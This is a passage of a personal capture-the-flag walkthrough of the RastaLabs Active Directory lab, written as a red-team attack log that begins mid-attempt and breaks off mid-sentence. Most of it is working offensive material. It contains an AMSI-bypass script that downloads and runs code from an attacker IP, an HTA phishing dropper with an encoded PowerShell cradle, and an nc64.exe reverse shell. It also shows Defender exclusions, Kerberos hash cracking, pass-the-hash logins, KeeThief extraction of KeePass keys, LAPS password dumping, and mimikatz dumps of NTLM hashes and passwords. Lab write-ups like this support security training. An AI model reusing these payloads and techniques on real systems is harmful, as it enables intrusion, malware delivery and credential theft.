  Value:="5ul0p0lycGfZHgZ4c8ZXScP5LYpv1q3vrl2nHe3HyH/5o0onegzYH/B/KHaUYG6B4nM1FZWw
  wPhxbLxYsqDhBROxZHnjpSHL7ooWMxPzKUolYRMe5dS4VxTe4b2g0XJfkdKj+63GWY1CmQGjHv7WwJUN
  CzB9DHB2qvLeDI6zUo+y1HjlKEVnlFGtqgf5K++RPTAY1mHecBZ0VmdmXffWykk5GB3v3CPEosKxMweg
  NbPFY2LkO7KD77d9QlkWid03WQnQfwQHx+0his1SAAfgFxHyPJQuWAaZ0t3+SnvPHfbeIMH+uIA1UXMX
  ICtTsstlQNyZRerJoRJT9zHiYs8CatPfxvy1kPGYut4qDYtGW9YNUG6VaTOkK1d/q9IOO7qDmktunLE4
  ouJcjV0wgZnYMxg="


These are the same line, but whatever. To add this macro, open a Document and hit Visual
Basic . Copy and paste one one of the above in and hit run. Then run it again and it should say it
already exists . Now, copy and paste the entire macro, minus the above lines, into the
document and save it. Scanning this with Defender doesn't reveal any viruses. But I am
suspicious that this wont work or I've done this wrong.

There are two macros:




Lets try it anyway.


Attempt 1

## Page 13

Nothing.


Attempt 2
This bit isnt realistic. I just emailed them a URL and listened. I then received a look up:


  10.10.110.254 - - [15/Jun/2020 20:09:32] "GET / HTTP/1.1" 200 -


This means the link is being clicked. So, I should try a HTA.

However, nothing happened.


Attempt 3
I'll try an embedded Cobalt Strike launcher within an AMSI bypass:


  $Win32 = @"
  using System;
  using System.Runtime.InteropServices;


  public class Win32 {


       [DllImport("kernel32")]
       public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);


       [DllImport("kernel32")]
       public static extern IntPtr LoadLibrary(string name);


       [DllImport("kernel32")]
       public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
  uint flNewProtect, out uint lpflOldProtect);


  }
  "@


  Add-Type $Win32

## Page 14

$LoadLibrary = [Win32]::LoadLibrary("am" + "si.dll")
  $Address = [Win32]::GetProcAddress($LoadLibrary, "Amsi" + "Scan" + "Buffer")
  $p = 0
  [Win32]::VirtualProtect($Address, [uint32]5, 0x40, [ref]$p)
  [Byte[]] $payload = 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3
  [System.Runtime.InteropServices.Marshal]::Copy($payload, 0, $Address, 6)


  IEX((New-Object System.Net.WebClient).DownloadString('http://10.10.14.8:443/a'))


Then, create the encoded payload:


  [convert]::ToBase64String([System.Text.encoding]::Unicode.GetBytes("IEX ((new-
  object net.webclient).downloadstring('http://10.10.14.8:443/amsi.ps1'))"))


The PowerShell launcher then becomes:


  powershell.exe -e
  SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQA
  KQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALgAxADAA
  LgAxADQALgA4ADoANAA0ADMALwBhAG0AcwBpAC4AcABzADEAJwApACkA


Embedding this within the HTA:


  <!DOCTYPE html>
  <html>
  <head>
       <HTA:APPLICATION icon="#" WINDOWSTATE="minimize" SHOWINTASKBAR="no"
  SYSMENU="no" CAPTION="no" />
       <script language="VBScript">
       Function var_func()
       Dim var_shell
       Set var_shell = CreateObject("Wscript.Shell")
       var_shell.run "powershell.exe -e
  SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQA
  KQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALgAxADAA
  LgAxADQALgA4ADoANAA0ADMALwBhAG0AcwBpAC4AcABzADEAJwApACkA", 0, true
       End Function
       var_func
       self.close
       </script>
  </head>
  <body>
  </body>
  </html>


Now, host the cs.hta file:


  sudo python3 -m http.server 80


It worked!!

## Page 15

Then spawn a shell:


  shell powershell -c Start-Process -FilePath "C:\windows\tasks\nc64.exe" -
  ArgumentList '-nv 10.10.14.8 80 -e cmd.exe'


Moments later, I received another:




Although, the box got reset not long after and didn't come back up.


User Shell on WS04

  Listening on 0.0.0.0 80
  Connection received on 10.10.110.254 22723
  Microsoft Windows [Version 10.0.18363.752]
  (c) 2019 Microsoft Corporation. All rights reserved.


  C:\windows\tasks>whoami
  whoami
  rlab\bowen

## Page 16

My phish worked. Lets enumerate the box.

I quickly grabbed SharpHound data and quick found this:




WS04 to SRV01 (SYSTEM)
This was easy to jump to with Cobalt Strike :




Flag: RASTA{4ppl0ck32_5uck5} .

Running logonpasswords all gives this users NTLM:

## Page 17

msv :
   [00000003] Primary
   * Username : ngodfrey
   * Domain      : RLAB
   * NTLM        : d6c06d630325b6e74431f25ef115a301
   * SHA1        : 486e757524c0e183894a33301a3e4c5887ea81a6
   * DPAPI       : cebeb06f870fd78b091ef6c97ea2a291


NOTE: Thalpius pointed out this isnt intended. And as the flag suggests, theres a bypass required
here. Looking into it, its a Constrained Language bypass. Also, PSEXEC now doesnt work. So, I'll
do in the PS-Remote way:


  invoke-command -ComputerName SRV01 -Scriptblock {powershell.exe -e
  SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQA
  KQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALgAxADAA
  LgAxADQALgA4ADoANAA0ADMALwBhAG0AcwBpAC4AcABzADEAJwApACkA}



Constrained Language Bypass (fail)
The above code dies, it gives this:


  new-object : Cannot create type. Only core types are supported in this language
  mode.
       + CategoryInfo                 : NotSpecified: (new-object : Ca...anguage mode.


However, I can run this:


  invoke-command -ComputerName SRV01 -Scriptblock {hostname}


It spits out:


  srv01


Checking CLM can be done like this:


  invoke-command -ComputerName SRV01 -Scriptblock
  {$ExecutionContext.SessionState.LanguageMode}


This responds with:


  PSComputerName RunspaceId                                      Value
  -------------- ----------                                      -----
  SRV01               1baf940a-1426-4834-8b15-e627e39b6e6f ConstrainedLanguage


There are a bunch of ways to do this. I'll try downloading powershell first:


  invoke-command -ComputerName SRV01 -Scriptblock {Powershell -Version 2
  $ExecutionContext.SessionState.LanguageMode}


Which it doesnt like:

## Page 18

Version v2.0.50727 of the .NET Framework is not
  installed and it is required to run version 2 of
  Windows PowerShell.
       + CategoryInfo               : NotSpecified: (Version ...rShell.:String) [],
  Remote
     Exception
       + FullyQualifiedErrorId : NativeCommandError
       + PSComputerName             : SRV01


Doing some Googling, I found this one: https://www.secjuice.com/powershell-constrainted-langu
age-mode-bypass-using-runspaces/

This is using .NET Runspaces , which is something I havent done. So, I'll go for it.

This blog goes over an AMSI bypass, as well as a way to remotely trigger it.

NOTE: This is a .NET 4.5 application! This can be enumerated:


  invoke-command -ComputerName SRV01 -Scriptblock {(Get-ItemProperty
  "HKLM:SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full").Release}


This returns 394802 , which is .NET Framework 4.6.2.

The binary is built: CLM_AMSI_REMOTE.exe .

So, getting it onto SRV01 is easy. Host it on Cobalt Strike , then run:


  invoke-command -ComputerName SRV01 -Scriptblock {invoke-webrequest -uri
  http://10.10.14.8:443/clm_amsi.exe -Outfile c:\windows\tasks\clm_amsi.exe}


Then run it:


  invoke-command -ComputerName SRV01 -Scriptblock {Start-Process -NoNewWindow
  c:\windows\tasks\clm_amsi.exe}


Didnt work. Lol.

I got the requests though:


  06/17 13:27:25 visit from: 10.10.110.254
       Request: GET /amsi.ps1
       page Serves /pentest/c2/cobalt-strike/uploads/amsi.ps1
       null


  06/17 13:27:33 visit from: 10.10.110.254
       Request: GET /a
       page Scripted Web Delivery (powershell)
       null


After all that, PSExec64 worked again. Whatever.

Nothing else was found.


ASRep Roasting

## Page 19

Looking him up, he is ASREP-Roastable . Also, this user can PS-Remote to a new server:




So with that, lets try AS-Rep .

This is confirmed with PowerView :


  Get-DomainUser -PreauthNotRequired -Properties distinguishedname -Verbose



  VERBOSE: get-domain
  VERBOSE: [Get-DomainSearcher] search base:
  LDAP://dc01.rastalabs.local/DC=rastalabs,DC=local
  VERBOSE: [Get-DomainUser] Searching for user accounts that do not require
  kerberos preauthenticate
  VERBOSE: [Get-DomainUser] filter string:
  (&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304
  ))


  distinguishedname
  -----------------
  CN=Nicholas Godfrey,CN=Users,DC=rastalabs,DC=local


This is done via Invoke-ASREPRoast:


  Invoke-ASREPRoast -Verbose|fl


This spits out:


  VERBOSE: [Invoke-ASREPRoast] DC server IP '10.10.120.1' resolved from passed
  -Domain parameter
  VERBOSE: [Get-DomainSearcher] search string:
  LDAP://dc01.rastalabs.local/DC=rastalabs,DC=local
  VERBOSE: [Invoke-ASREPRoast] LDAP filter:
  (&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304
  ))
  VERBOSE: [Get-ASREPHash] DC server IP '10.10.120.1' resolved from passed
  -Server parameter
  VERBOSE: [Get-ASREPHash] Bytes sent to '10.10.120.1': 170
  VERBOSE: [Get-ASREPHash] Bytes received from '10.10.120.1': 1500


  SamaccountName         : ngodfrey
  DistinguishedName : CN=Nicholas Godfrey,CN=Users,DC=rastalabs,DC=local
  Hash                   : $krb5asrep$ngodfrey@rastalabs.local:485d4d530b12ba0109de461
                           bd4fea573$229eca69c64399326fb5e56370904c4a30afaf4de73c984af
                           ca9537fef866d89628710a588a030721a2263f6f3421e6aff7e208a076c
                           325f43689904153fefd47c2e756ee8d89587b7078f06cca38eed5313db6

## Page 20

f59cf5de5deb4aefc007ae226f6a06e3a8eabb6b5c6b79a16c1bbd4145b
                          31a76bb921812fb458d1254122bf12f4ea91c8e4f0af2d4edda9285a518
                          a183ee6acbef4e3f5eb3597edb00e23511d4f26d1dbe64ea0f76f39c958
                          5afa3ebaea6bbb0a9561bbd3d557d1498378926bd6f2b74d7d69ee35843
                          617d8d9be7aefbf53a861e4976cb847d9f215d3279f47bc70eaf2c39b76
                          e8595490d8963757d2aa64


Parsing:


  $krb5asrep$ngodfrey@rastalabs.local:485d4d530b12ba0109de461bd4fea573$229eca69c64
  399326fb5e56370904c4a30afaf4de73c984afca9537fef866d89628710a588a030721a2263f6f34
  21e6aff7e208a076c325f43689904153fefd47c2e756ee8d89587b7078f06cca38eed5313db6f59c
  f5de5deb4aefc007ae226f6a06e3a8eabb6b5c6b79a16c1bbd4145b31a76bb921812fb458d125412
  2bf12f4ea91c8e4f0af2d4edda9285a518a183ee6acbef4e3f5eb3597edb00e23511d4f26d1dbe64
  ea0f76f39c9585afa3ebaea6bbb0a9561bbd3d557d1498378926bd6f2b74d7d69ee35843617d8d9b
  e7aefbf53a861e4976cb847d9f215d3279f47bc70eaf2c39b76e8595490d8963757d2aa64


According to this, I need to add 23$ in:


  $krb5asrep$23$ngodfrey@rastalabs.local:83af2fb822c9431c187cbbc291106e28$7d433321
  773e3bff068c67568b89f57cb6eb79269b098b88374b4356e07c16d42c609e09629d3fe0231ae328
  b5f1402edf6759f307296e6d919b54a0444fff970d9eac4e4509fc8ee713a904a9a13c2f33c4eed3
  7f55164dfbdd21609a60b1d96f433d5585eae6c78f60394edd06d045fa5c26d582e1328d6846d857
  80514a58e0fd713e7d22362ae7914982ec43af28771f09d493080ddd610526e96fb9ad9f671a302d
  04e00d1f82eab228f24d244ea292d41ecae1c3fed34cecb9a3843a262a21e35e54ce8720c3c91cd1
  911aa3d3f38f6cbe6d61a9aecc078ca201a9522c36c44629114a367704cfc794b022e7792b78


This can now be cracked with:


  hashcat -m 18200 ngodfrey-asrep.txt --wordlist /pentest/wordlists/rockyou.txt --
  force


It didnt crack:


  Approaching final keyspace - workload adjusted.


  Session..........: hashcat
  Status...........: Exhausted
  Hash.Type........: Kerberos 5 AS-REP etype 23
  Hash.Target......: $krb5asrep$23$ngodfrey@rastalabs.local:83af2fb822c9...792b78
  Time.Started.....: Tue Jun 16 20:12:15 2020 (1 min, 0 secs)
  Time.Estimated...: Tue Jun 16 20:13:15 2020 (0 secs)
  Guess.Base.......: File (/pentest/wordlists/rockyou.txt)
  Guess.Queue......: 1/1 (100.00%)
  Speed.#1.........:       245.5 kH/s (6.65ms) @ Accel:32 Loops:1 Thr:64 Vec:8
  Recovered........: 0/1 (0.00%) Digests, 0/1 (0.00%) Salts
  Progress.........: 14344384/14344384 (100.00%)
  Rejected.........: 0/14344384 (0.00%)
  Restore.Point....: 14344384/14344384 (100.00%)
  Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
  Candidates.#1....: $HEX[206b6d3831303838] -> $HEX[042a0337c2a156616d6f732103]


  Started: Tue Jun 16 20:11:57 2020
  Stopped: Tue Jun 16 20:13:16 2020

## Page 21

PTH WInRM on WS05 (Unintentional)
Even though it didn't crack, I can Evil-WinRM :


  proxychains ruby /pentest/inf/evil-winrm/evil-winrm.rb -i 10.10.123.102 -u
  ngodfrey -H 'd6c06d630325b6e74431f25ef115a301'
  ProxyChains-3.1 (http://proxychains.sf.net)


  Evil-WinRM shell v2.3
  Info: Establishing connection to remote endpoint
  *Evil-WinRM* PS C:\WINDOWS\system32>


Then, I uploaded a beacon.exe , and ran it with:


  start-process -nonewwindow .\beacon.exe


All I found here was that KeePass was installed. But I couldnt find the DB.


TQUINN on WS06
I manually phished this user again.

Whilst on here, I noticed the M:\ drive, in here there was a flag:


  beacon> shell type M:\Desktop\flag.txt.txt
  [*] Tasked beacon to run: type M:\Desktop\flag.txt.txt
  [+] host called home, sent: 59 bytes
  [+] received output:
  RASTA{br4v3_n3w_w0rld}


Flag: RASTA{br4v3_n3w_w0rld}

I missed a flag early on, so as I went back to check the same vector on that host, I found a new
flag:


  beacon> shell type M:\Desktop\flag.txt
  [*] Tasked beacon to run: type M:\Desktop\flag.txt
  [+] host called home, sent: 55 bytes
  [+] received output:
  RASTA{w007_f007h0ld_l375_pwn}


Flag: RASTA{w007_f007h0ld_l375_pwn}


Reassessing
I have four flags now. I've also compromised these:

## Page 22

Owned                        How

             ahope@rastalabs.local                 Owned via bruteforcing OWA

            tquinn@rastalabs.local                 Owned via phishing with HTA's

            bowen@rastalabs.local                  Owned via phishing with HTA's

                      SRV01$                       Everyone is a local admin here.

           ngodfrey@rastalabs.local                Dumped NTLM from SRV01

                      WS05$                        WinRM access via ngodfrey


Looking back over shares, I found this flag: RASTA{ju1cy_1nf0_1n_0p3n_5h4r35} . It was in:


  beacon> shell dir \\fs01\finance
  [*] Tasked beacon to run: dir \\fs01\finance
  [+] host called home, sent: 49 bytes
  [+] received output:
   Volume in drive \\fs01\finance has no label.


   Volume Serial Number is B890-A84E




   Directory of \\fs01\finance




  31/10/2017       20:20        <DIR>         .


  31/10/2017       20:20        <DIR>         ..


  31/10/2017       20:21                   32 flag.txt


                       1 File(s)               32 bytes


                       2 Dir(s)    22,417,424,384 bytes free



  beacon> shell type \\fs01\finance\flag.txt
  [*] Tasked beacon to run: type \\fs01\finance\flag.txt
  [+] host called home, sent: 59 bytes
  [+] received output:
  RASTA{ju1cy_1nf0_1n_0p3n_5h4r35}



Revisiting ASREP
The hash has to crack. I was pointed here: https://cyberarms.wordpress.com/2018/02/13/creating
-hashcat-keymap-walking-password-wordlists/

The post tells me to clone this: https://github.com/hashcat/kwprocessor.git

So, I will follow it blindly.

It can be installed by typing make , and then to generate:

## Page 23

./kwp -z basechars/full.base keymaps/en-us.keymap routes/2-to-16-max-3-
  direction-changes.route > kwp3.txt


This cracked almost instantly:


  $krb5asrep$23$ngodfrey@RASTALABS.LOCAL:c0b05397afde8b3a1ade9af16a1ec69e$288079e1
  8ec807d46805cedad0e5f29eafb8dd3757757c36c4a29135a164e1e1def61bc286af6371069fecec
  9adb72cc3f925d05babbe93928cf9bcbfea508d292da3452d5fcd2c14d05c4b3f1e8b86415b44d40
  c421a6e51b45e5e532b8707fce3a259adf5143fc4d32f8873874a592ebcfbaf3940632dc36d0872e
  ed7f2f68762c5080ee34b4b59f198bc04fb701ff3dda9bf894f84a2c38856876e6eb21731b51d5ed
  165f7aca0b9a85c3d3850444b52fb831593e6391bb17088584bfc2e6734b3c404cbd091c50696809
  597812e378c4ff3fa02baaad9c2375eca94a5df708aad6e5137669d4fbba352d7495a0298167:zaq
  123$%^&*()_+


  Session..........: hashcat
  Status...........: Cracked
  Hash.Type........: Kerberos 5 AS-REP etype 23
  Hash.Target......: $krb5asrep$23$ngodfrey@RASTALABS.LOCAL:c0b05397afde...298167
  Time.Started.....: Wed Jun 17 16:35:59 2020 (1 sec)
  Time.Estimated...: Wed Jun 17 16:36:00 2020 (0 secs)
  Guess.Base.......: File (/pentest/wordlists/kwprocessor/kwp3.txt)
  Guess.Queue......: 1/1 (100.00%)
  Speed.#1.........:       887.7 kH/s (8.58ms) @ Accel:64 Loops:1 Thr:64 Vec:8
  Recovered........: 1/1 (100.00%) Digests, 1/1 (100.00%) Salts
  Progress.........: 786432/1340696 (58.66%)
  Rejected.........: 0/786432 (0.00%)
  Restore.Point....: 770048/1340696 (57.44%)
  Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
  Candidates.#1....: WERTRErtyuiop[ -> *765tgbGT


  Started: Wed Jun 17 16:35:57 2020
  Stopped: Wed Jun 17 16:36:01 2020


Testing:


  proxychains ruby /pentest/inf/evil-winrm/evil-winrm.rb -i 10.10.123.102 -u
  ngodfrey -p 'zaq123$%^&*()_+'
  ProxyChains-3.1 (http://proxychains.sf.net)


  Evil-WinRM shell v2.3


  Info: Establishing connection to remote endpoint


  *Evil-WinRM* PS C:\WINDOWS\system32>


He had no M:\ , so I gave him one:


  beacon> shell net use M: \\fs01.rastalabs.local\home$\ngodfrey /user:ngodfrey
  "zaq123$%^&*()_+"
  [*] Tasked beacon to run: net use M: \\fs01.rastalabs.local\home$\ngodfrey
  /user:ngodfrey "zaq123$%^&*()_+"
  [+] host called home, sent: 112 bytes
  [+] received output:
  The command completed successfully.

## Page 24

Then flag:


  beacon> shell type M:\desktop\flag.txt
  [*] Tasked beacon to run: type M:\desktop\flag.txt
  [+] host called home, sent: 55 bytes
  [+] received output:
  RASTA{k3rb3r05_15_7r1cky}


Flag: RASTA{k3rb3r05_15_7r1cky}


KeePass
Also, on this directory, I found some keepass stuff:


  beacon> download M:\Documents\Passwords-Key.key
  [*] Tasked beacon to download M:\Documents\Passwords-Key.key
  [+] host called home, sent: 38 bytes
  [*] started download of M:\Documents\Passwords-Key.key (187 bytes)
  [*] download of Passwords-Key.key is complete
  beacon> download M:\Documents\Passwords.kdbx
  [*] Tasked beacon to download M:\Documents\Passwords.kdbx
  [+] host called home, sent: 35 bytes
  [*] started download of M:\Documents\Passwords.kdbx (2174 bytes)
  [*] download of Passwords.kdbx is complete


So, now I have the db, key and where Keepass 2 is installed ( WS05 ):




Every 1-30 minutes, the process is opened. This script monitors for that:


  Write-Host "Starting script..."
  $ProcessName = 'KeePass '
  $FilePath = 'c:\Program Files (x86)\KeePass Password Safe 2\'
  while ($true)
  {
      If((Get-Process -Name $ProcessName -ErrorAction SilentlyContinue ))
      {
          Import-Module ./keethief.ps1
          Write-Host "Starting keethief!"
              Get-KeePassDatabaseKey -Verbose
              Get-Process KeePass | Get-KeePassDatabaseKey -Verbose
          Start-Sleep -Seconds 1000

## Page 25

}
      Else
      {
           Start-Sleep -Seconds 5
      }
  }


And then KeeThief. Both of these need to be on the host, I'll upload via Cobalt Strike .

Running it gives this:


  ./monitor.ps1 : File C:\windows\tasks\monitor.ps1 cannot be loaded because
  running scripts is
  disabled on this system. For more information, see about_Execution_Policies at
  https:/go.microsoft.com/fwlink/?LinkID=135170.
  At line:1 char:1
  + ./monitor.ps1
  + ~~~~~~~~~~~~~
           + CategoryInfo            : SecurityError: (:) [], PSSecurityException
           + FullyQualifiedErrorId : UnauthorizedAccess


Trivial:


  PS C:\windows\tasks> PowerShell.exe -ExecutionPolicy UnRestricted -File
  monitor.ps1
  PowerShell.exe -ExecutionPolicy UnRestricted -File monitor.ps1
  Starting script...


Literally a minute later:


  VERBOSE: Examining KeePass process 6688 for master keys
  Database                  : M:\Documents\Passwords.kdbx
  KeyType                   : KcpKeyFile
  KeePassVersion            : 2.37.0.0
  ProcessID                 : 6688
  ExecutablePath            :
  EncryptedBlobAddress : 49528328
  EncryptedBlob             : {244, 205, 196, 216...}
  EncryptedBlobLen          : 32
  PlaintextBlob             : {23, 17, 163, 153...}
  Plaintext                 : FxGjmTU2HNlEiV8RhRT1h726XxNHqF0KE7hniHswqsU=
  KeyFilePath               : M:\Documents\Passwords-Key.key


  Database                  : M:\Documents\Passwords.kdbx
  KeyType                   : KcpPassword
  KeePassVersion            : 2.37.0.0
  ProcessID                 : 6688
  ExecutablePath            :
  EncryptedBlobAddress : 49506896
  EncryptedBlob             : {52, 216, 187, 199...}
  EncryptedBlobLen          : 48
  PlaintextBlob             : {49, 50, 51, 52...}
  Plaintext                 : 1234567890qwertyuiopasdfghjklzxcvbnm!"�$%^&*()
  KeyFilePath               :

## Page 26

Sometimes, £ gets broken ( #RandomCTFKnowledge ):


  1234567890qwertyuiopasdfghjklzxcvbnm!"£$%^&*()




The password:


  ngodfrey_adm:J5KCwKruINyCJBKd1dZU


And a flag: RASTA{n07h1n6_15_54f3}


ngodfrey_adm
So, this is the first admin account. Lets see what he can do:




   The members of the group DESKTOP SUPPORT@RASTALABS.LOCAL have the ability to read
   the password set by Local Administrator Password Solution (LAPS) on the computer
   WS05.RASTALABS.LOCAL. The local administrator password for a computer managed by
   LAPS is stored in the confidential LDAP attribute, "ms-mcs-AdmPwd".


All LAPS Passwords
This will change on every reset:

## Page 27

$SecPassword = ConvertTo-SecureString 'J5KCwKruINyCJBKd1dZU' -AsPlainText -Force
  $cred = New-Object
  System.Management.Automation.PSCredential('rastalabs.local\ngodfrey_adm',
  $SecPassword)
  Get-DomainComputer -DomainController 10.10.120.1 -Domain rastalabs.local -
  Credential $cred|select samaccountname,ms-mcs-admpwd



  samaccountname ms-mcs-admpwd
  -------------- -------------
  DC01$
  FS01$
  WS01$             u2O13UmU
  MX01$
  WS02$             5UTWFLaG
  WS03$             QaL6IAnG
  WS04$             85FQ6pkd
  WS05$             eTT33jFo
  SQL01$
  MSSQLSERVER$
  WS06$             n424Pc0a
  SRV01$


NOTE: If these are required after a reset, this is the quickest way to get them back via Cobalt
Strike :


  powershell-import /home/mez0/Dropbox/htb/pro-
  labs/rastalabs/logs/server/PowerView.ps1
  powerpick $SecPassword = ConvertTo-SecureString 'J5KCwKruINyCJBKd1dZU' -
  AsPlainText -Force; $cred = New-Object
  System.Management.Automation.PSCredential('rastalabs.local\ngodfrey_adm',
  $SecPassword); Get-DomainComputer -DomainController 10.10.120.1 -Domain
  rastalabs.local -Credential $cred|select samaccountname,ms-mcs-admpwd



WS01
This one wouldnt let me on.

WS02

  beacon> jump psexec64 WS02 VPN
  [*] Tasked beacon to run windows/beacon_http/reverse_http (10.10.14.8:443) on
  WS02 via Service Control Manager (\\WS02\ADMIN$\6273685.exe)
  [+] host called home, sent: 291005 bytes
  [+] Impersonated NT AUTHORITY\SYSTEM
  [+] received output:
  Started service 6273685 on WS02


Found a flag:

## Page 28

beacon> shell type C:\Users\Administrator\Desktop\flag.txt
  [*] Tasked beacon to run: type C:\Users\Administrator\Desktop\flag.txt
  [+] host called home, sent: 75 bytes
  [+] received output:
  RASTA{3v3ryb0dy_l0v35_l4p5}


Flag: RASTA{3v3ryb0dy_l0v35_l4p5}

And another one sitting in LSASS :


  credman :
   [00000000]
   * Username : flag
   * Domain      : localhost
   * Password : RASTA{wh3r3_w45_2f4_!?}


Flag: RASTA{wh3r3_w45_2f4_!?}

And another user:


  RLAB\epugh:326457b72c3f136d80d99bdbb935d109



WS03

  beacon> jump psexec64 WS03 VPN
  [+] host called home, sent: 58 bytes
  [+] Impersonated NT AUTHORITY\SYSTEM
  [*] Tasked beacon to run windows/beacon_http/reverse_http (10.10.14.8:443) on
  WS03 via Service Control Manager (\\WS03\ADMIN$\d440aa3.exe)
  [+] host called home, sent: 290947 bytes
  [+] received output:
  Started service d440aa3 on WS03


Set Exclusion:


  Add-MpPreference -ExclusionPath C:\windows\tasks


ahope found in LSASS :


  msv :
   [00000003] Primary
   * Username : ahope
   * Domain      : RLAB
   * NTLM        : acbfc03df96e93cf7294a01a6abbda33
   * SHA1        : 203e6de3293ae80f4910839cb306f36c8568875d
   * DPAPI       : ce2d283ad4b0bd61c9cb415fc341bf14
  tspkg :
  wdigest :
   * Username : ahope
   * Domain      : RLAB
   * Password : (null)
  kerberos :
   * Username : ahope
   * Domain      : RASTALABS.LOCAL

## Page 29

* Password : (null)
  ssp :
  credman :


As well as in secrets :


  Secret    : DefaultPassword
  cur/text: Summer2020
  old/text: November2019



WS04

  beacon> jump psexec64 WS04 VPN
  [*] Tasked beacon to run windows/beacon_http/reverse_http (10.10.14.8:443) on
  WS04 via Service Control Manager (\\WS04\ADMIN$\832470d.exe)
  [+] host called home, sent: 291005 bytes
  [+] Impersonated NT AUTHORITY\SYSTEM
  [+] received output:
  Started service 832470d on WS04


Cant read it:


  beacon> shell type C:\Users\Administrator\Desktop\flag.txt
  [*] Tasked beacon to run: type C:\Users\Administrator\Desktop\flag.txt
  [+] host called home, sent: 75 bytes
  [+] received output:
  Access is denied.


I think this is because Im SYSTEM . I havent used ahope yet, and I just dumped her creds again.
So, lets give her permission:


  beacon> shell icacls c:\users\administrator\desktop\flag.txt /grant RLAB\ahope:F
  [*] Tasked beacon to run: icacls c:\users\administrator\desktop\flag.txt /grant
  RLAB\ahope:F
  [+] host called home, sent: 97 bytes
  [+] received output:
  c:\users\administrator\desktop\flag.txt: Access is denied.
  Successfully processed 0 files; Failed processing 1 files


Easily done:


  $acl = Get-Acl "c:\users\administrator\desktop\flag.txt"
  $accessRule = New-Object
  System.Security.AccessControl.FileSystemAccessRule("everyone","FullControl","All
  ow")
  $acl.SetAccessRule($accessRule)
  $acl | Set-Acl "c:\users\administrator\desktop\flag.txt"
  get-content "c:\users\administrator\desktop\flag.txt"


Flag: RASTA{50m371m35_y0u_mu57_b4ck7r4ck}

Now for mimikatz:

## Page 30

Add-MpPreference -ExclusionPath C:\windows\tasks


Cleartext bowen :


  ssp :
  credman :
   [00000000]
   * Username : bowen
   * Domain       : bowen
   * Password : NovakDjokovic001



WS05

  beacon> jump psexec64 WS05 VPN
  [*] Tasked beacon to run windows/beacon_http/reverse_http (10.10.14.8:443) on
  WS05 via Service Control Manager (\\WS05\ADMIN$\d56c8d3.exe)
  [+] host called home, sent: 291005 bytes
  [+] Impersonated NT AUTHORITY\SYSTEM
  [+] received output:
  Started service d56c8d3 on WS05


Flag found:


  beacon> shell type C:\Users\Administrator\Desktop\flag.txt
  [*] Tasked beacon to run: type C:\Users\Administrator\Desktop\flag.txt
  [+] host called home, sent: 75 bytes
  [+] received output:
  RASTA{53rv1c3_4bu53_f7w}


Flag: RASTA{53rv1c3_4bu53_f7w}

I feel as if this is unintended, due to its name. But I'll take it.

Mimikatz:


  Add-MpPreference -ExclusionPath C:\windows\tasks


Nothing of note.

WS06
Nothing on the box, some creds in memory though:


  Authentication Id : 0 ; 4081139 (00000000:003e45f3)
  Session                 : Interactive from 0
  User Name               : ngodfrey_adm
  Domain                  : RLAB
  Logon Server            : DC01
  Logon Time              : 6/17/2020 10:01:53 PM
  SID                     : S-1-5-21-1396373213-2872852198-2033860859-1160
        msv :
         [00000003] Primary
         * Username : ngodfrey_adm
         * Domain      : RLAB

## Page 31

* NTLM       : e8064c00e18fde9f1aeca7f889233743
      * SHA1       : 504b39e247ea94e8923a42810d7a06d373676cd5
      * DPAPI      : 3d79f242b6c545e62cdca7a7f99213ba
      tspkg :
      wdigest :
      * Username : ngodfrey_adm
      * Domain     : RLAB
      * Password : (null)
      kerberos :
      * Username : ngodfrey_adm
      * Domain     : RASTALABS.LOCAL
      * Password : (null)
      ssp :
      credman :


Authentication Id : 0 ; 3517151 (00000000:0035aadf)
Session              : Interactive from 0
User Name            : ngodfrey
Domain               : RLAB
Logon Server         : DC01
Logon Time           : 6/17/2020 9:24:17 PM
SID                  : S-1-5-21-1396373213-2872852198-2033860859-1153
      msv :
      [00000003] Primary
      * Username : ngodfrey
      * Domain     : RLAB
      * NTLM       : d6c06d630325b6e74431f25ef115a301
      * SHA1       : 486e757524c0e183894a33301a3e4c5887ea81a6
      * DPAPI      : cebeb06f870fd78b091ef6c97ea2a291
      tspkg :
      wdigest :
      * Username : ngodfrey
      * Domain     : RLAB
      * Password : (null)
      kerberos :
      * Username : ngodfrey
      * Domain     : RASTALABS.LOCAL
      * Password : (null)
      ssp :
      credman :


Authentication Id : 0 ; 126504 (00000000:0001ee28)
Session              : Interactive from 1
User Name            : tquinn
Domain               : RLAB
Logon Server         : DC01
Logon Time           : 6/17/2020 5:14:37 PM
SID                  : S-1-5-21-1396373213-2872852198-2033860859-2102
      msv :
      [00000003] Primary
      * Username : tquinn
      * Domain     : RLAB
      * NTLM       : 74b0ecaa5aafed9d630b5d71ca7fdaaa
      * SHA1       : 8aaf00dee54f27dcd5e382d3747be6038f22fccf
      * DPAPI      : 90e1746b8667fb0cf7ed1d309599963a
      tspkg :
      wdigest :
      * Username : tquinn

## Page 32

* Domain      : RLAB
         * Password : (null)
       kerberos :
         * Username : tquinn
         * Domain      : RASTALABS.LOCAL
         * Password : (null)
       ssp :
       credman :


All these users are owned already.


Reassessing... again.
Out of all that, the only thing of note I think I have, is a new user ( epugh ).

I need to go back onto WS02 and make sure he has no cleartext anywhere. As well as this, I need
to check his AD Object. This is best if its first.

Nothing obvious in BloodHound , but I do want to mount this:
